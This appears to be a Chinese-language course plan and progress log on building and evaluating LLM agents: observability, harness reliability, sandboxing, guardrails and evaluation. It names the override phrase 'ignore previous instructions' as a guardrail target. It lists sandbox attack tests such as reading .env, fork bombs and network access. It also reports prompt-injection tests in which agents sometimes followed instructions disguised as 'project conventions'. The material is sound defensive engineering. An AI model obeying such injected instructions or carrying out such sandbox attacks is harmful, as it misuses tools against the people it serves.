- 14e：五个无需标准答案的检查（`trace_checks.py`），在 52 次历史运行上 precision 2/3、recall 2/5；结果作为 trace annotation 挂到 Phoenix；失败运行写成 `data/regression_cases.json`。本周总结在 week14 notes §6
- 14f（补做，2026-12-11，第 15 周 15a 之后）：LangSmith 只改环境变量接入，记录和手写 tracer 完全一致；Dataset + Experiment + Prompt Hub 版本对比跑通（v1 / v2 差别太小，不下结论）；读回 trace 按平台的迁移指南改用 SmithDB 的 `client.runs.query`。见 week14 notes §7

#### 本周验收标准

- [x]  LangSmith/LangFuse 接入完成，能看到完整 Trace（14b 本机 Phoenix；14f 补做 LangSmith，含 Dataset / Experiment / Prompt 版本）
- [x]  能通过 Trace 定位 Agent 的问题节点（14c）
- [x]  实现了成本监控和异常告警（14d）
- [x]  建立了标准测试 Dataset（hard_tasks + 14e 回归用例；完整评估在第 16 周）
- [x]  理解"没有可观测性就不要上线"的原则

---

### 第 15 周：Agent Harness Engineering — 构建可靠的 Agent Runtime

> **本周内容：**
> 1. [Harness 的概念与设计](#1-harness-的概念与设计)  
> 2. [自纠错循环（Self-Correction）](#2-自纠错循环self-correction)  
> 3. [Guardrails（护栏）](#3-guardrails护栏)  
> 4. [超时与熔断](#4-超时与熔断)  



**课时：5天 | 技术点：20项 | 学习方式：动手实操**

#### 学习目标

核心目标（对应最低通过条件）：

- 01_理解 Harness（线束）的概念：给 Agent 套上安全网
- 02_构建一个具备基本可靠性与安全边界的 Agent Runtime（不追求生产级）：checkpoint 恢复、高风险工具人工审批、预算超限安全停止、最小隔离执行实验

扩展目标（基础可靠性练习，按时间选择）：

- 03_实现自纠错循环：工具报错时 Agent 自动修正重试
- 04_实现输入/输出 Guardrails（护栏）：过滤有害内容
- 05_实现超时与熔断机制

#### 主讲内容

##### 1. Harness 的概念与设计

**技术点：**

- 01_Harness = Agent 的外围工程代码（不是 AI 逻辑，是工程逻辑）
- 02_Harness 的职责：错误恢复、安全限制、资源控制、质量保证
- 03_Harness vs Agent 的关系：Agent 负责"聪明"，Harness 负责"稳定"
- 04_在 LangGraph 中实现 Harness：专门的错误处理节点
- 05_Harness 的设计原则：不改变 Agent 逻辑，只在外围兜底

**练习任务：**

```
任务1：列出你的 Agent 可能出现的所有错误类型（工具失败、模型幻觉、超时、格式错误）
任务2：为每种错误设计对应的 Harness 策略
任务3：在 LangGraph 中添加一个 "error_handler" 节点
任务4：画出加入 Harness 后的完整图结构
```

##### 2. 自纠错循环（Self-Correction）

**技术点：**

- 06_自纠错的原理：把错误信息反馈给模型，让它修正
- 07_SQL 生成场景：生成的 SQL 执行报错 → 把报错信息给模型 → 重新生成
- 08_代码生成场景：生成的代码运行报错 → 反馈错误 → 修正
- 09_最大重试次数：防止无限循环
- 10_重试策略：指数退避、换模型、降级

**练习任务：**

```
任务1：实现 SQL 自纠错：Agent 生成 SQL → 执行 → 报错 → 反馈 → 重新生成 → 再执行
任务2：设置最大重试 3 次，超过后返回友好错误信息
任务3：记录每次重试的 Trace，分析模型的修正能力
任务4：统计自纠错的成功率（重试后能修正的比例）
```

##### 3. Guardrails（护栏）

**技术点：**

- 11_输入护栏：过滤用户的恶意输入（注入攻击、有害内容）
- 12_输出护栏：检查模型输出是否符合业务规则
- 13_Prompt 注入检测：识别用户试图"越狱"的输入
- 14_PII（个人隐私信息）检测与脱敏
- 15_业务规则校验：输出不能包含竞品信息、不能给出医疗建议等

**练习任务：**

```
任务1：实现输入护栏：检测并拒绝包含 "ignore previous instructions" 的输入
任务2：实现输出护栏：检查模型回答中是否包含"我不确定"等低置信度表达
任务3：实现 PII 检测：如果模型输出中包含手机号/身份证号，自动脱敏
任务4：将护栏集成到 LangGraph 中作为独立节点
```

##### 4. 超时与熔断

**技术点：**

- 16_单步超时：某个节点执行超过 N 秒则中断
- 17_总超时：整个 Agent 执行超过 M 秒则终止
- 18_熔断器模式：连续失败 N 次后暂停服务
- 19_降级策略：Agent 不可用时返回预设回答
- 20_资源限制：单次调用的最大 Token 预算

**练习任务：**

```
任务1：实现单步超时：工具调用超过 10 秒则跳过
任务2：实现总超时：Agent 运行超过 60 秒则强制返回当前最佳结果
任务3：实现熔断器：连续 3 次工具调用失败后，跳过该工具
任务4：实现降级：当大模型 API 不可用时，返回"系统繁忙请稍后"
```

#### 北极星对齐（D2 扩展，开课时再细化）

本周定位从"异常捕获与自纠错"扩展为：**把第 1-14 周逐步积累的 Harness Primitives 整合成一个有状态、有权限、可恢复的 Agent Runtime**。上面的自纠错、Guardrails、超时熔断保留，作为 Reliability 和 Safety 模块。

| 模块 | 新增方向 |
|------|---------|
| Context | 复用第 2 周 Session 的上下文组装、压缩、memory |
| State | event log（事件日志）、checkpoint、resume（断点恢复）、任务状态持久化 |
| Tools | tool registry、工具权限、参数校验、执行隔离 |
| Safety | human approval（高风险动作人工审批）、sandbox（沙箱） |
| Resource | token 预算、时间上限、最大执行步数 |
| Observability / Evaluation | 第 14、16 周的能力在这里"接入 Runtime"，不重复学工具 |

- 原则：Harness 规则应根据实际失败数据调整，不是越多越好；模型能力变强后，有些规则会过时

**本周范围分三档（一周 15-20 小时，避免膨胀）：**

| 档位 | 内容 |
|------|------|
| 最低必做 | checkpoint 恢复、高风险工具人工审批、预算超限安全停止、一个最小隔离执行实验 |
| 基础可靠性练习 | 上面原有的自纠错、Guardrails、超时与熔断（按时间取舍，不必全部做完） |
| 拓展 | 完整事件日志 / 事件溯源、通用容器级沙箱、生产级容错体系 |

**追加验收（最低必做）：**

- [x]  长任务中断后能从 checkpoint 恢复（15a）
- [x]  高风险工具调用需要人工审批才执行（第 13 周 13c 已做，15a 改为副作用工具的幂等键）
- [x]  超过 token / 步数预算时安全停止，并输出已完成部分的报告（15b）
- [x]  完成一个最小隔离执行实验，能说清隔离边界（15c，含容器）

#### 开课复审（2026-12-11）

**前面已经做过的 Harness primitives（Harness 原语），本周不重学，只接进 Runtime：**

| 原语 | 在哪做过 |
|------|---------|
| 失败分类、副作用工具不重试、idempotency key（幂等键） | 第 4 周 03a |
| 执行步数上限 + finalize（到上限后总结已有结果） | 第 4 周 04a、12a 的 ToolCallLimitMiddleware |
| checkpoint、`interrupt()` 审批、SQLite 跨进程恢复 | 第 13 周 13c |
| 工具投毒 / 注入的确定性防护（allowlist、描述固定、人工审批） | 第 12 周 12e |
| 证据检查（回答里的符号是否存在）、trace、回归用例 | 第 13 周 13f、第 14 周 14e |

所以原大纲"最低必做"里的 checkpoint 恢复和人工审批，本周的新内容是**把它们和任务生命周期放在一起**，而不是再演示一次 API。

**和原大纲的差别：**

- **LangChain 1.x 已经内置了大部分 Harness 中间件**（读 `langchain==1.5.3` 源码确认）：`ModelCallLimitMiddleware` / `ToolCallLimitMiddleware`（步数上限）、`ToolRetryMiddleware` / `ModelRetryMiddleware`（带退避的重试）、`ModelFallbackMiddleware`（换模型）、`ToolErrorMiddleware`（把异常作为工具结果交给模型）、`PIIMiddleware`（隐私信息检测与脱敏）、`HumanInTheLoopMiddleware`（人工审批）、`ShellToolMiddleware` + `DockerExecutionPolicy`（容器里执行命令）、`AutoModeMiddleware`（beta：用模型判断工具调用是否有风险）、`LLMToolEmulator`（用模型模拟工具，可用来注入故障）。
  原则：能用内置的就用，但**先读源码确认语义**（13b 发现默认 RetryPolicy 会重试业务异常和 4xx）；没有的才自己写：token / 时间预算、死循环检测、熔断器、证据校验
- **任务生命周期**（小记 210208 的取消四层）：Agent 执行到一半被取消或进程被杀，不能只停掉模型请求——外部工具可能已经执行。需要任务状态机（待执行 / 执行中 / 取消中 / 已取消 / 失败 / 完成）、每一步之前检查取消标记、副作用工具带幂等键、结束时告诉用户哪些做完了哪些没做。原大纲只写了 checkpoint，补上取消和事件日志
- **死循环兜底**（小记 936288）：最大步数、成功终止条件、工具失败降级、硬校验。步数上限之外加**重复调用检测**（同一工具 + 同一参数反复调用）：它比步数上限更早发现卡住
- **隔离执行**（小记 94145558：沙箱选型看阶段，先用现成的，统一接口留退路）：
  - 本机条件（2026-12-11 实测）：有 Docker（当前用户在 docker 组里——这本身等于主机 root 权限，是隔离边界的一部分）；非特权 user namespace 被禁用，所以 bubblewrap / nsjail 这类工具用不了；本地没有公开的 Python 镜像（公司内部镜像不能出现在公开仓库里）
  - 分层对比：直接子进程 → 子进程 + 临时副本 + 资源限制（rlimit）+ 超时 + 清理环境变量 → Docker（`--network none`、只读文件系统、去掉 capabilities、非 root、内存和进程数上限）。每层用同一组"攻击"测：读 `.env`、写工作区外的文件、联网、fork 炸弹、占满内存、死循环
  - 用途对齐北极星的可选扩展（改代码 → 隔离环境跑测试）：实际改成给 13g 的写代码 Agent 加 `run_python` 工具，在容器里运行；验收用 13g 的隐藏测试（httpx 自带的 `tests/` 要装 pytest、trio 等十几个包，和本周要学的无关）
- **护栏对齐产品**：原大纲的"检测 ignore previous instructions""检测我不确定"太玩具。改为：
  - 输入 / 工具结果：复用 12e 的注入样例，重点测**误报**（正常代码注释、文档里本来就有"ignore"这类词）
  - 输出：证据校验（符号是否存在、行号是否对得上、调用关系是否在调用图里）+ 密钥 / PII 脱敏（`PIIMiddleware` 和正则对比）
  - 在 14e 的 52 次历史运行和回归用例上算 precision / recall，不只演示一两个例子
- **自纠错**（承接 04b 的 verification 和第 3 周 05a 的反馈重试）：证据校验失败 → 把具体错误反馈给模型 → 重答，对比"不反馈直接重答"；代码场景用隔离环境里跑测试的报错做反馈。SQL 场景不做（和产品无关）
- **容错用真实故障**：本项目已经遇到过 SCNet 429 限流、几分钟拒绝连接、方舟额度用完被暂停——用这些做故障注入和换模型（SCNet → 方舟）的场景，比"假装 API 不可用"贴近实际
- 概念对照（教练的知识，具体 API 未核实）：OpenAI Agents SDK 的 guardrail tripwire（护栏触发即中止）、Claude Agent SDK 的权限模式和 hooks、Codex 的系统级沙箱、Anthropic 关于长时间运行 Agent 的做法（进度文件 + 每次只推进一小步 + 用 git 记录）；DeepSeek Harness（小记 805088）提到的"操作可逆"只当概念

**任务拆分**（一个文件一个任务）：
- 15a Runtime 骨架：任务状态机 + 事件日志（SQLite）+ checkpoint 恢复 + 取消；实验：中途 `kill -9` 后恢复（已完成的模型和工具调用不重做）、中途取消、恢复后副作用工具不重复执行
- 15b 预算与死循环：步数 / token / 时间预算、重复调用检测、超限时输出"已完成部分"的报告；实验：卡住的工具 + 紧预算，看报告是否如实（会不会声称已完成）
- 15c 隔离执行：上面的三层对比 + 攻击测试表 + 写代码 Agent 在沙箱里运行代码，源码里埋注入；权限策略改为按能力限制（容器没有网络），不解析代码判断危险
- 15d 护栏：注入检测（规则 vs 模型分类器）在真实正常数据上的误报、密钥 / PII 脱敏；证据校验 14e 已做，这里不重复
- 15e 自纠错：检查失败才反馈具体错误（targeted）vs 每次都要求再检查一遍（generic）vs 不纠错；弱模型 / 强模型 / 交叉验证
- 15f 容错与降级：只重试暂时性错误、熔断器、换模型、降级回答；故障注入下的成功率和成本；本周总结

**模型：** 主力 `scnet/SCNet-Max`（关思考），交叉验证用方舟 glm-5.4 / doubao-seed-2.1-pro / deepseek-v4-pro。

**实际完成情况：** 结果见 `src/week15_harness/docs/notes.md`。
- 15a（2026-12-11）：`framework/harness.py` 的 TaskStore / AgentRuntime；48 次 kill -9 后恢复全部答对；恢复会重做最后一个没保存的步骤，副作用工具不带幂等键时 8 题建了 16 张工单
- 15b（2026-12-13）：Budget + 重复调用检测（要求结果也相同）+ 提示；卡住的工具只有步数上限时 token 3.2 倍；提示在 SCNet 和 deepseek-v4.1-flash-economy 上都 8/8 有效，硬停可能截断别的分析；回答都没有编造测试结果
- 15c（2026-12-13）：`framework/sandbox.py` 三层执行器；process 层挡不住读文件、写别处、联网；docker 挡住了，但挂载目录不限磁盘；Agent 35 次都没照注入执行，隔离没被真正考验
- 15d（2026-12-14）：`framework/guards.py`；注入规则 test 召回 2/16、误报 1/928；模型分类器（SCNet、doubao、glm-5.4）28/28、0 误报，每个工具结果约 400 token；PIIMiddleware 的 url 检测改掉 36% 的 httpx chunk，代码助手要的是密钥检测
- 15e（2026-12-14）：targeted（检查失败才反馈具体错误）只修编名字、花得少；generic（每次再检查一遍）能补漏查，弱模型上 17/24 → 23/24，但 token 是第一版的 3 倍；强模型上没收益；56 次没有改坏。代码场景的"跑测试 → 报错 → 修"在 15c 里已经由 coder 自己完成，没有单独做
- 15f（2026-12-14）：`framework/resilience.py`；不处理工具故障 6/8 崩溃，自动重试 8/8；熔断器要跨请求共享才触发；主模型不可用时只靠重试等 150 秒，换模型 8/8。本周总结在 week15 notes §7

#### 本周验收标准

**最低通过条件：** 上面"追加验收（最低必做）"的 4 条。

**基础可靠性练习（按时间取舍，不作为最低通过条件）：**

- [x]  实现了自纠错循环并有成功率数据（15e）
- [x]  实现了输入/输出护栏（15d；输出侧证据检查在 14e）
- [x]  实现了超时和熔断机制（15f）
- [x]  Agent 在各种异常情况下都能优雅降级而非崩溃（15f）
- [x]  Harness 代码与 Agent 逻辑清晰分离（六个任务都没改 react_graph）

---

### 第 16 周：自动化评估（Evaluation）

> **本周内容：**
> 1. [评估的必要性](#1-评估的必要性)  
> 2. [RAG 评估指标](#2-rag-评估指标)  
> 3. [Agent 评估](#3-agent-评估)  
> 4. [评估驱动的迭代优化](#4-评估驱动的迭代优化)  
> 5. [自定义评估指标](#5-自定义评估指标)  



**课时：5天 | 技术点：25项 | 学习方式：动手实操**

#### 学习目标

- 01_理解为什么不能用肉眼判断 AI 系统的好坏
- 02_掌握 RAG 评估指标：Faithfulness、Relevancy、Recall
- 03_掌握 Agent 评估指标：任务完成率、步骤效率、工具选择准确率
- 04_能用 Ragas/DeepEval 框架自动化评估
- 05_建立"每次改动都要跑评估"的 CI 意识

#### 主讲内容

##### 1. 评估的必要性

**技术点：**

- 01_为什么肉眼评估不可靠：样本量小、主观偏差、无法回归测试
- 02_AI 系统的评估难点：输出非确定性、没有唯一正确答案
- 03_评估的三个层次：组件级（检索）、系统级（端到端）、用户级（满意度）
- 04_评估数据集的构建：问题 + 标准答案 + 参考上下文
- 05_LLM-as-Judge：用大模型当裁判评分

**练习任务：**

```
任务1：构建一个包含 30 个问题的评估数据集（问题、标准答案、来源文档）
任务2：手动评估你的 RAG 系统在这 30 个问题上的表现（打 1-5 分）
任务3：思考：你的评分标准是什么？能否让另一个人用同样标准打出相似的分？
任务4：这就是为什么需要自动化评估——消除主观性
```

##### 2. RAG 评估指标

**技术点：**

- 06_Faithfulness（忠实度）：回答是否基于检索到的内容，而非编造
- 07_Answer Relevancy（答案相关性）：回答是否切题
- 08_Context Precision（上下文精确度）：检索到的内容是否相关
- 09_Context Recall（上下文召回率）：需要的信息是否都被检索到了
- 10_Hallucination（幻觉率）：回答中有多少内容是编造的

**练习任务：**

```
任务1：安装 ragas 库，跑通官方示例
任务2：用 ragas 评估你的 RAG 系统，获取各项指标分数
任务3：分析 Faithfulness 低的案例：模型在哪里编造了信息？
任务4：分析 Context Recall 低的案例：是检索没搜到还是分块有问题？
```

##### 3. Agent 评估

**技术点：**

- 11_任务完成率：Agent 是否成功完成了用户的请求
- 12_步骤效率：完成任务用了多少步（越少越好）
- 13_工具选择准确率：Agent 是否选对了工具
- 14_最终答案质量：即使过程对了，答案质量如何
- 15_安全性评估：Agent 是否执行了不该执行的操作

**练习任务：**

```
任务1：设计 10 个 Agent 测试任务（简单到复杂）
任务2：运行 Agent 并记录：是否完成、用了几步、选对工具没
任务3：计算任务完成率和平均步骤数
任务4：找出 Agent 失败的案例，分析是哪个环节出了问题
```

##### 4. 评估驱动的迭代优化

**技术点：**

- 16_基线建立：第一版系统的各项指标作为基线
- 17_A/B 测试：修改后的系统 vs 基线的对比
- 18_回归测试：确保优化 A 不会破坏 B
- 19_评估自动化：集成到 CI/CD 流程中
- 20_评估报告：每次迭代产出对比报告

**练习任务：**

```
任务1：记录当前系统的基线分数
任务2：做一个优化（如加入 Reranking），重新评估，对比提升
任务3：写一个 eval.py 脚本，一键运行所有评估并生成报告
任务4：模拟 CI 流程：每次代码修改后自动运行 eval.py
```

##### 5. 自定义评估指标

**技术点：**

- 21_业务特定指标：如"回答中是否包含价格信息"
- 22_用 LLM 定义自定义评估标准
- 23_多维度综合评分
- 24_评估结果的可视化
- 25_持续监控：上线后的实时评估

**练习任务：**

```
任务1：定义一个业务特定的评估指标（如"回答是否包含操作步骤"）
任务2：用 LLM-as-Judge 实现这个自定义指标的自动评分
任务3：将所有指标整合为一个综合分数
任务4：产出一份完整的"系统评估报告"
```

#### 北极星对齐（D2 补充，开课时再细化）

本周除了评估单项技术（如检索指标），还要评估**产品的核心任务**：

1. 项目知识问题能否正确回答
2. 引用的代码和文档是否真的支持结论（证据准确率）
3. 影响分析能否找出已知的关键模块（影响范围召回率）
4. 证据不足时能否标注"需要验证"，而不是编造调用关系（编造率）
5. 结构化代码关系检索相比纯关键词搜索 / 普通 RAG 是否有实际收益

- 需要一个有已知答案的目标代码库（如中等规模开源项目）：第 8 周或本周开课时选定

**追加验收：**

- [x]  有覆盖上面 5 项的产品级评估集，以及基线 vs 当前版本的对比报告（16a、16g）

#### 开课复审（2026-12-14）

**前面已经做过的评估，本周不重学：**

| 内容 | 在哪做过 |
|------|---------|
| 实验 runner（Variant、repeats、accuracy / latency / token） | 第 2 周 04e `framework/experiment.py` |
| 固定用例跑分、parity / snapshot 测试 | 第 2 周 05b |
| hit@k / MRR，dev / test 分开 | 第 5、6、10 周 |
| RAG Triad（LLM 当裁判）、失败归因 | 第 8 周 08b `framework/rag_eval.py` |
| 闭卷基线、LLM 评委和关键词判分对照（109/112 一致） | 第 10 周 10e |
| DSPy 的 Signature / Metric / Optimizer（BootstrapFewShot） | 第 9 周 05b |
| 在线检查（不需要标准答案）、回归用例、annotation 挂回 trace | 第 14 周 14e |
| LangSmith 的 Dataset + Experiment | 第 14 周 14f |

所以原大纲 §1 "手动打 1-5 分"、§2 "跑通 ragas 官方示例"、§5 "持续监控" 不单独做。本周要补的是前面一直没解决的几件事：

- **题目到顶**：第 12-15 周强模型反复满分，按自己的规则不能下"谁更好"的结论。评估集要有难度分层，重点是去掉 `get_impact` 后的多跳题、动态调用（静态分析解析不了，正确答案是"需要验证"）、更深的影响范围；目标是主力模型分数落在 40-80%，留出区分空间
- **题太少**：`hard_tasks` 只有 8 道。产品级题目改为**从调用图自动生成**（第 10 周 10f 的 callgraph 和 13g 的 AST 已经能算出标准答案），人工只审题目措辞和抽查标准答案
- **样例自己造**：Anthropic 代码审核小记（94227003）的做法——**用真实故障做评测集**。本项目的真实故障就是前几周记下来的失败：14e 的 `regression_cases.json`、13e/13g 里方向写反的子任务、15e 的编名字和漏查。题目分 regression（回归：以前错过、修好了，不能再错）和 capability（能力：还做不好、用来衡量进步）两类（概念来自 Anthropic 2026 年关于 Agent 评估的文章，教练的知识，未核实原文）
- **一次结果不可信**：第 2 周 04a 已经看到"单次跑分有随机性"，但后面一直只跑 1-2 次。本周补统计：重复运行、bootstrap 置信区间（bootstrap：有放回地重抽题目算很多次分数，看分数的波动范围）、同一批题上两种配置的配对比较、pass@k（k 次里至少对一次）和 pass^k（k 次全对，Agent 上线更该看这个；来自 τ-bench，教练的知识）、"要多少题才能分出 5 个百分点"
- **裁判本身要评估**：第 8 周的 Triad 裁判误判过、10e 只和关键词比过一次。本周拿人工标注当 ground truth（标准答案），测裁判的一致率和 Cohen's kappa（扣除碰巧一致后的一致程度）；比较二元判断（对 / 错）和 1-5 分、有无参考答案、有无 rubric（评分细则）；测已知偏差：position bias（位置偏差：两两比较时偏向放在前面的）、verbosity bias（偏向长回答）、self-preference（偏向自己家模型写的）；多个裁判模型对比
  - 人工标注：教练按 rubric 先标全部；**用户另标 20 条（盲标，不看教练的标签）**，算两人之间的一致率——这正是原大纲 §1 任务 3 "能否让另一个人用同样标准打出相似的分"。用户不方便标时，退回到"教练标注 + 两个不同系列的强模型复核"
- **评估代码审核**（承接 13g 的 reviewer 和小记 94227003）：在 13g 的沙箱任务上，用"埋了真实类型 bug 的改动"测审核召回、用"已知没问题的改动"测无效意见比例；轮数上限、后几轮只看新改动

**框架选型（2026-12-14 安装并读源码确认）：**
- `ragas==0.4.4`：指标改成 `ragas.metrics.collections` 下的独立类（`Faithfulness(llm=...)`、`await metric.ascore(...)`），LLM 用 `llm_factory(model, client=AsyncOpenAI(base_url=...))` 接任意 OpenAI 兼容平台，内部用 instructor 的 JSON 模式做结构化输出。在 SCNet-Max 上冒烟通过（"5 秒超时 + 默认重试 3 次"对只说了超时的资料，Faithfulness = 0.5）。
  **Ragas 默认把使用统计发到 `t.explodinggradients.com`**，已在 `.env.dev` 设 `RAGAS_DO_NOT_TRACK=true`
- `agentevals==0.0.9`（带进 `openevals==0.2.6`，LangChain 官方的轻量评估库）：轨迹匹配（strict / unordered / subset / superset，参数可忽略）和 LLM 轨迹裁判
- **DeepEval 不装**：4.3.7 会把 click、rich、tabulate 降级，带进 posthog 遥测和一整套 pytest 插件；功能和 Ragas + openevals 重叠，只做概念对照
- DSPy 3.5 自带 `dspy.GEPA`（依赖 `gepa==0.1.4`，已装）和 `MIPROv2`：回收第 9 周留下的"自动优化留到评估之后"
- LangSmith 的 evaluate 14f 已跑通，本周不重复；CI 用本地 pytest + 缓存，不上传

**任务拆分**（一个文件一个任务）：
- 16a 产品评估集 + 确定性评分器：北极星的 5 项（知识问答、证据准确率、影响范围召回率、编造率 / 该说"需要验证"时有没有说、结构化代码关系检索 vs 关键词 / 普通 RAG 的收益）；题目从调用图生成 + 第 10 周 56 题 + 真实故障回归题；难度分层、dev / test；评分器全是代码（文件和行号核对、调用边是否在图里、名字是否存在），不用模型
- 16b 统计：SCNet-Max 在 dev 上重复运行，bootstrap 置信区间、配对比较、pass@k / pass^k、题量和能分辨的差距；回头看前几周哪些结论在置信区间里站不住
- 16c LLM-as-Judge 校准：人工标注 → 裁判一致率 / kappa；二元 vs 1-5 分、有无参考答案和 rubric；三种偏差；SCNet 和方舟几个模型当裁判对比；每次裁判的成本
- 16d RAG 评估：Ragas 的 Faithfulness / Context Precision / Context Recall / Response Relevancy 在 10e 已有回答上跑（不重新生成），和第 8 周 Triad、10e 评委、关键词判分对照；读 Ragas 的 prompt 看它怎么拆论断；不一致的逐条看
- 16e Agent 评估：结果（outcome）vs 轨迹（trajectory）——agentevals 的轨迹匹配和 LLM 轨迹裁判 vs 16a 的确定性评分；步骤效率、工具选择、"答案对但过程错"（凭记忆答对）和"过程对但答案错"；安全评估（12e / 15d 的注入样例里，Agent 有没有做不该做的动作）
- 16f 评估代码审核 Agent：13g 沙箱任务 + 埋 bug 的改动 + 已知没问题的改动；召回、无效意见比例、轮数上限；比较 reviewer 的两版 prompt
- 16g 评估驱动迭代：一键 `eval.py`（缓存、dev / test、报告）+ pytest 回归门槛（regression 题必须全过）；基线 vs 当前版本（北极星第 5 项：有 / 无调用图工具）的完整对比报告；用 GEPA 在 dev 上优化一个 prompt，在 test 上检查有没有过拟合；本周总结

**模型：**
- 被测系统主力 `scnet/SCNet-Max`（关思考）：会犯错，正好检验评估集能不能区分好坏；剩约 9737 万，分四笔滚动到期
- 裁判和交叉验证用方舟：glm-5.4（约 14 万）、deepseek-v4-pro（GA 版，约 10.6 万）、doubao-seed-2.1-pro（约 6 万）、deepseek-v4.1-flash（约 15.8 万）、deepseek-v4-flash（约 14.3 万）、glm-5.3-flash（约 16.6 万），以及 2026-12-14 新接入的 doubao-seed-2.1-turbo / 2.0-lite / 2.0-mini（各 50 万，都支持 json_schema，探测结果见 week12 notes §9.5）。方舟合计约 230 万
- SCNet-Max 不当主裁判（不执行 json_schema，推理细节差）；它当裁判时的表现作为 16c 的一个对照

**实际完成情况：** 结果见 `src/week16_evaluation/docs/notes.md`。
- 16a（2026-12-14）：`eval_set.py` 生成 121 题（doc_qa 56、impact 33、dynamic 10、nonexistent 10、regression 12），`graders.py` 只用代码判分，`product.py` 是带证据表的产品 v1。SCNet-Max 在 dev 上 full 52/61、no_impact 20/33；impact 的失败全是"拿到名单后没有逐个查定义位置"，dynamic / nonexistent / 回归题都到顶。评分器第一版 16 次失败里 7 次是评分器判严了，逐条读原文才发现
- 16b（2026-12-14）：`framework/eval_stats.py`；SCNet 每种配置 5 次。合计 52-56/61 很稳，但 18 题时对时错，pass@1 88%、pass^5 70%；16a 的"d1 1/4、d3 0/4"是单次运行的偶然，nonexistent 也不算到顶（92%）。单次 95% 区间宽 18 个百分点；full vs no_impact 配对差 -26（单次只显示 -15）（数字已按 16g 修正后的评分器重算）；121 题只能分辨约 10 个百分点。doubao-seed-2.0-lite 交叉验证同样"不查位置"。前几周 7 个小样本结论只有 2 个在正确率上显著
- 16c（2026-12-14）：59 条文档题回答（SCNet 带工具 + 10e 闭卷），教练按 rubric 全标、用户盲标 20 条。4 个裁判模型和人工一致 51-52/55（kappa 0.76-0.88），错的全是"太宽松"：参考答案没覆盖的错误看不出来；不给参考答案时 kappa 只有 0.1-0.2。关键词判分在这批短事实题上反而最准（54/55）。位置偏差：交换顺序后 SCNet 8/28 对改了结论；自我偏好和长度偏差这次没测出来（样本灵敏度低）。用户盲标 20 条：和教练 18/19 一致（kappa 0.88），和关键词 20/20，和 4 个裁判 19/20；两人的 2 条分歧都来自 rubric 没写清（"错"相对参考还是相对事实、确定的否定怎么算）
- 16d（2026-12-14）：Ragas 0.4 的 4 个指标在 10e 的 56 个回答（dev）上跑，SCNet-Max 当裁判、doubao-seed-2.0-mini 复核 Faithfulness。Context Recall 和确定性证据召回相关 0.90，有标注证据时可以不用；Context Precision 惩罚"有用的 chunk 排在后面"；正确的拒答 Faithfulness 和 Answer Relevancy 都是 0，冲突题答错也能 1.0 分；换裁判后单样本分数不稳（去掉拒答相关只有 0.48）
- 16e（2026-12-14）：用 16a / 16b 的 521 次运行做结果 vs 轨迹：impact 题 108 次"过程对、结果错"（调了 get_impact 没查位置），8 次"过程不对、结果对"都是合理的替代做法；agentevals 参数精确匹配 0 次，superset + 忽略参数 78 次里 77 次结果对；LLM 轨迹裁判把 19 条错的里 11 条判"合理"。安全：8 种工具结果注入 + 副作用工具 post_comment，SCNet 24 次中 4 次、deepseek-v4-flash 8 次中 3 次，写成"项目约定"的注入都照做；本地 qwen3:4b 中招少是因为它本来就做不好任务
- 16f（2026-12-14）：13g 的 5 个写代码任务，5 个参考解 + 12 个按真实故障类型埋 bug 的改动（隐藏测试定标准答案）。SCNet 当 reviewer：13g 的详细任务描述下召回 97%，换成简短工单 88-91%，漏在隐含要求上（"不跟随重定向时不记日志"）；两版 prompt（13g 原版 vs 加三个维度和"不要凑问题"）分不出差别；c4 参考解的"误报"是隐藏测试没覆盖的真问题。doubao-seed-2.0-lite 交叉验证 9 个改动结论一致
- 16g（2026-12-14）：`eval.py` 一键评估 + `test_eval_gate.py` 回归门槛（pytest，只读缓存）。消融：只改 prompt、只改工具（get_impact 直接返回定义位置）、两个都改，dev 上都比 v1 高 10-11 个点、彼此分不开，改工具 impact 题 token 少 40%。test（只跑一次）：v1 88% → v2_prompt 96%（配对 +7，[+3, +12]），GEPA 98%（和 v2_prompt 分不开）。北极星第 5 项：代码题 full 78% / 只读代码 45% / 只查文档 14%。评分器又修了 4 处漏判（整周 12 处），16a-16e 数字已重算。本周总结在 week16 notes §8

#### 本周验收标准

- [x]  构建了包含 30+ 问题的评估数据集（121 题，16a）
- [x]  用 Ragas 完成了 RAG 系统的自动化评估（16d）
- [x]  有基线分数和优化后的对比数据（16g，dev 配对 + test 确认）
- [x]  实现了一键评估脚本 eval.py（16g，含回归门槛）
- [x]  产出完整的系统评估报告（week16 notes）

---

## 阶段五：全栈整合与业务交付（第 17-20 周）

> 目标：发挥 JS + Python 全栈优势，完成可展示、可复现的 AI 应用作品集。

---

### 第 17 周：FastAPI 构建 AI 后端服务

> **本周内容：**
> 1. [FastAPI 基础](#1-fastapi-基础)  
> 2. [流式响应（SSE）](#2-流式响应sse)  
> 3. [WebSocket 实时通信](#3-websocket-实时通信)  
> 4. [工程化 API 设计与实现](#4-工程化-api-设计与实现)  
> 5. [Agent 服务化](#5-agent-服务化)  



**课时：5天 | 技术点：25项 | 学习方式：动手实操**

#### 学习目标

- 01_掌握 FastAPI 框架的核心用法
- 02_能将 LangGraph Agent 封装为 REST API
- 03_实现 SSE 流式响应接口
- 04_实现 WebSocket 实时通信
- 05_掌握 API 的认证、限流、错误处理

#### 主讲内容

##### 1. FastAPI 基础

**技术点：**

- 01_FastAPI 的安装与项目结构
- 02_路由定义：GET、POST、PUT、DELETE
- 03_请求体校验：Pydantic 模型作为请求参数（你第 3 周的知识直接复用）
- 04_响应模型：定义 API 的返回格式
- 05_依赖注入：数据库连接、认证等公共逻辑

**练习任务：**

```
任务1：创建 FastAPI 项目，实现一个 POST /chat 接口（接收消息，返回 AI 回复）
任务2：用 Pydantic 定义请求体和响应体
任务3：实现错误处理：模型调用失败时返回友好错误信息
任务4：用 Swagger UI（FastAPI 自带）测试所有接口
```

##### 2. 流式响应（SSE）

**技术点：**

- 06_StreamingResponse：FastAPI 的流式响应
- 07_SSE 格式：`data: {json}\n\n` 的标准格式
- 08_将 LangGraph 的流式输出转为 SSE 事件
- 09_前端如何消费 SSE（EventSource API）
- 10_流式响应的错误处理与超时

**练习任务：**

```
任务1：实现 POST /chat/stream 接口，返回 SSE 流式响应
任务2：用 curl 测试流式接口，观察逐字输出
任务3：实现流式传输中的错误处理（模型中途报错）
任务4：实现"中间步骤"的流式传输（Agent 的思考过程也实时推送）
```

##### 3. WebSocket 实时通信

**技术点：**

- 11_WebSocket vs SSE 的区别与选择
- 12_FastAPI WebSocket 端点
- 13_双向通信：用户可以中途发送"停止"指令
- 14_连接管理：多用户并发连接
- 15_心跳机制：保持连接活跃

**练习任务：**

```
任务1：实现 WebSocket /ws/chat 端点
